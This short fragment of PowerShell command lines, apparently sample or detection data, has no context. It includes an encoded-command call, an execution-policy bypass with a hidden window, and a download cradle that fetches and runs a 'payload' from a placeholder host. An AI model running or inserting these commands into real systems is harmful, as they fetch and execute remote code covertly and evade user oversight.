$cmd = "-EncodedCommand"
powershell -enc SGVsbG8gV29ybGQ=
powershell -ExecutionPolicy Bypass -WindowStyle Hidden
IEX(New-Object Net.WebClient).DownloadString('http://example.com/payload')
